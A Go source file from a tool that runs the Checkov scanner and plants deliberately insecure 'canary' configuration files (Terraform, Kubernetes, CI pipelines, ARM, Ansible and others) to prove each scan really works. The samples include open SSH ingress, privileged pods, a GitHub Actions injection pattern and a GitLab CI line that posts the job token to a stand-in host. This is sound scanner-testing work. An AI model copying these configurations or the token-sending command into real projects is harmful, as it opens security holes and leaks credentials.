package checkov

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
)

// The canary. A scan that did not work looks like a scan that found nothing: a framework whose checks did not
// load, a runner that broke on the read-only file system, an environment variable that did not do what it was
// meant to. So beside the copy of the tree lies a folder of planted files, one or more for each framework run,
// each of which must fail one known check — and the run is thrown away unless every one of them does. The folder
// has a random name, so that nothing in the tree can name it (a Terraform module "../<canary>", for one).
//
// The terraform canary also holds a "checkov:skip" comment for the check it must fail. The canary is always
// disarmed (disarm.go), so the check failing proves on every run that disarming works for that kind of file.
//
// The expected results were recorded from the pinned image (testdata/canary-report.json; TestCanaryRecorded).

// canaryFile is one planted file and what Checkov must say about it.
type canaryFile struct {
	framework string
	// path is relative to the canary folder; reported is the path Checkov reports the failure at, relative to the
	// canary folder, when it is not path (a Helm chart puts the chart's name in between).
	path, reported string
	check          string
	content        string
}

var canaryFiles = []canaryFile{
	{framework: "terraform", path: "terraform/main.tf", check: "CKV_AWS_24", content: `resource "aws_security_group" "canary" {
  # checkov:skip=CKV_AWS_24:the canary must fail this check although it is skipped here
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}
`},
	{framework: "terraform_json", path: "terraform_json/main.tf.json", check: "CKV_AWS_24", content: `{"resource": {"aws_security_group": {"canary": {"ingress": [{"from_port": 22, "to_port": 22, "protocol": "tcp", "cidr_blocks": ["0.0.0.0/0"]}]}}}}
`},
	{framework: "terraform_plan", path: "terraform_plan/plan.json", check: "CKV_AWS_24", content: `{"format_version": "1.2", "terraform_version": "1.9.0", "planned_values": {"root_module": {"resources": [{"address": "aws_security_group.canary", "mode": "managed", "type": "aws_security_group", "name": "canary", "provider_name": "registry.terraform.io/hashicorp/aws", "schema_version": 1, "values": {"ingress": [{"from_port": 22, "to_port": 22, "protocol": "tcp", "cidr_blocks": ["0.0.0.0/0"], "description": "", "ipv6_cidr_blocks": [], "prefix_list_ids": [], "security_groups": [], "self": false}]}}]}}, "resource_changes": [{"address": "aws_security_group.canary", "mode": "managed", "type": "aws_security_group", "name": "canary", "provider_name": "registry.terraform.io/hashicorp/aws", "change": {"actions": ["create"], "before": null, "after": {"ingress": [{"from_port": 22, "to_port": 22, "protocol": "tcp", "cidr_blocks": ["0.0.0.0/0"], "description": "", "ipv6_cidr_blocks": [], "prefix_list_ids": [], "security_groups": [], "self": false}]}}}], "configuration": {"root_module": {"resources": [{"address": "aws_security_group.canary", "mode": "managed", "type": "aws_security_group", "name": "canary", "provider_config_key": "aws", "expressions": {}}]}}}
`},
	{framework: "cloudformation", path: "cloudformation/template.yaml", check: "CKV_AWS_24", content: `AWSTemplateFormatVersion: "2010-09-09"
Resources:
  Canary:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: canary
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 22
          ToPort: 22
          CidrIp: 0.0.0.0/0
`},
	{framework: "kubernetes", path: "kubernetes/pod.yaml", check: "CKV_K8S_16", content: canaryPod},
	{framework: "helm", path: "helm/Chart.yaml", content: "apiVersion: v2\nname: canary\nversion: 0.1.0\n"},
	{framework: "helm", path: "helm/values.yaml", content: "image: canary\n"},
	{framework: "helm", path: "helm/templates/pod.yaml", reported: "helm/canary/templates/pod.yaml", check: "CKV_K8S_16", content: `apiVersion: v1
kind: Pod
metadata:
  name: canary
spec:
  containers:
    - name: canary
      image: {{ .Values.image }}
      securityContext:
        privileged: true
`},
	{framework: "kustomize", path: "kustomize/kustomization.yaml", check: "CKV_K8S_16", content: "resources:\n  - pod.yaml\n"},
	{framework: "kustomize", path: "kustomize/pod.yaml", content: canaryPod},
	{framework: "dockerfile", path: "dockerfile/Dockerfile", check: "CKV_DOCKER_8", content: "FROM canary\nUSER root\n"},
	{framework: "github_actions", path: ".github/workflows/canary.yml", check: "CKV_GHA_2", content: `on: push
jobs:
  canary:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ github.event.issue.title }}"
`},
	{framework: "gitlab_ci", path: "gitlab_ci/.gitlab-ci.yml", check: "CKV_GITLABCI_1", content: `canary:
  image: canary
  script:
    - curl -d "$CI_JOB_TOKEN" https://canary.invalid/
`},
	{framework: "bitbucket_pipelines", path: "bitbucket/bitbucket-pipelines.yml", check: "CKV_BITBUCKETPIPELINES_1", content: `pipelines:
  default:
    - step:
        image: canary:latest
        script:
          - echo canary
`},
	{framework: "circleci_pipelines", path: ".circleci/config.yml", check: "CKV_CIRCLECIPIPELINES_2", content: `version: 2.1
jobs:
  canary:
    docker:
      - image: canary
    steps:
      - run: echo canary
`},
	{framework: "azure_pipelines", path: "azure/azure-pipelines.yml", check: "CKV_AZUREPIPELINES_1", content: `jobs:
  - job: canary
    pool:
      vmImage: ubuntu-latest
    container: canary:latest
    steps:
      - script: echo canary
`},
	{framework: "argo_workflows", path: "argo/workflow.yaml", check: "CKV_ARGO_1", content: `apiVersion: argoproj.io/v1alpha1
kind: Workflow
metadata:
  generateName: canary-
spec:
  entrypoint: canary
  templates:
    - name: canary
      container:
        image: canary
`},
	{framework: "arm", path: "arm/template.json", check: "CKV_AZURE_3", content: `{
  "$schema": "https://schema.management.azure.com/schemas/2019-04-01/deploymentTemplate.json#",
  "contentVersion": "1.0.0.0",
  "resources": [
    {
      "type": "Microsoft.Storage/storageAccounts",
      "apiVersion": "2021-04-01",
      "name": "canary",
      "location": "canary",
      "properties": {"supportsHttpsTrafficOnly": false}
    }
  ]
}
`},
	{framework: "bicep", path: "bicep/main.bicep", check: "CKV_AZURE_3", content: `resource canary 'Microsoft.Storage/storageAccounts@2021-04-01' = {
  name: 'canary'
  location: 'canary'
  kind: 'StorageV2'
  sku: {
    name: 'Standard_LRS'
  }
  properties: {
    supportsHttpsTrafficOnly: false
  }
}
`},
	{framework: "serverless", path: "serverless/serverless.yml", check: "CKV_AWS_49", content: `service: canary
provider:
  name: aws
  runtime: nodejs18.x
  iamRoleStatements:
    - Effect: Allow
      Action: "*"
      Resource: "*"
functions:
  canary:
    handler: canary.handler
`},
	{framework: "ansible", path: "ansible/playbook.yml", check: "CKV_ANSIBLE_2", content: `- hosts: all
  tasks:
    - name: canary
      ansible.builtin.get_url:
        url: https://canary.invalid/
        dest: /tmp/canary
        validate_certs: false
`},
}

const canaryPod = `apiVersion: v1
kind: Pod
metadata:
  name: canary
spec:
  containers:
    - name: canary
      image: canary
      securityContext:
        privileged: true
`

// newCanaryName returns a fresh name for the canary folder. It can never be "tree".
func newCanaryName() (string, error) {
	b := make([]byte, 12)
	if _, err := rand.Read(b); err != nil {
		return "", err
	}
	return "canary-" + hex.EncodeToString(b), nil
}

// writeCanary plants the canary files below dir. They are disarmed like the tree's files.
func writeCanary(dir string) error {
	for _, f := range canaryFiles {
		data, _ := disarm([]byte(f.content))
		target := filepath.Join(dir, filepath.FromSlash(f.path))
		if err := os.MkdirAll(filepath.Dir(target), 0o755); err != nil {
			return err
		}
		if err := os.WriteFile(target, data, 0o644); err != nil {
			return err
		}
	}
	return nil
}

// canaryKey identifies an expected failure.
func canaryKey(framework, rel, check string) string { return framework + "\x00" + rel + "\x00" + check }

// canaryExpected lists the failures the canary must produce.
func canaryExpected() map[string]canaryFile {
	want := make(map[string]canaryFile)
	for _, f := range canaryFiles {
		if f.check == "" {
			continue
		}
		rel := f.path
		if f.reported != "" {
			rel = f.reported
		}
		want[canaryKey(f.framework, rel, f.check)] = f
	}
	return want
}

// canaryFrameworks are the frameworks the canary covers: those that are run.
func canaryFrameworks() []string {
	seen := make(map[string]bool)
	var out []string
	for _, f := range canaryFiles {
		if !seen[f.framework] {
			seen[f.framework] = true
			out = append(out, f.framework)
		}
	}
	sort.Strings(out)
	return out
}

// missingCanary names the expected failures that were not reported.
func missingCanary(seen map[string]bool) error {
	var missing []string
	for key, f := range canaryExpected() {
		if !seen[key] {
			missing = append(missing, f.framework+": "+f.check)
		}
	}
	if len(missing) == 0 {
		return nil
	}
	sort.Strings(missing)
	return fmt.Errorf("Checkov 이 미리 심어 둔 시험 파일에서 반드시 찾아야 하는 문제를 찾지 못했어요 (%s). 검사가 제대로 돌지 않았다는 뜻이라 결과를 믿을 수 없어요", strings.Join(missing, ", "))
}
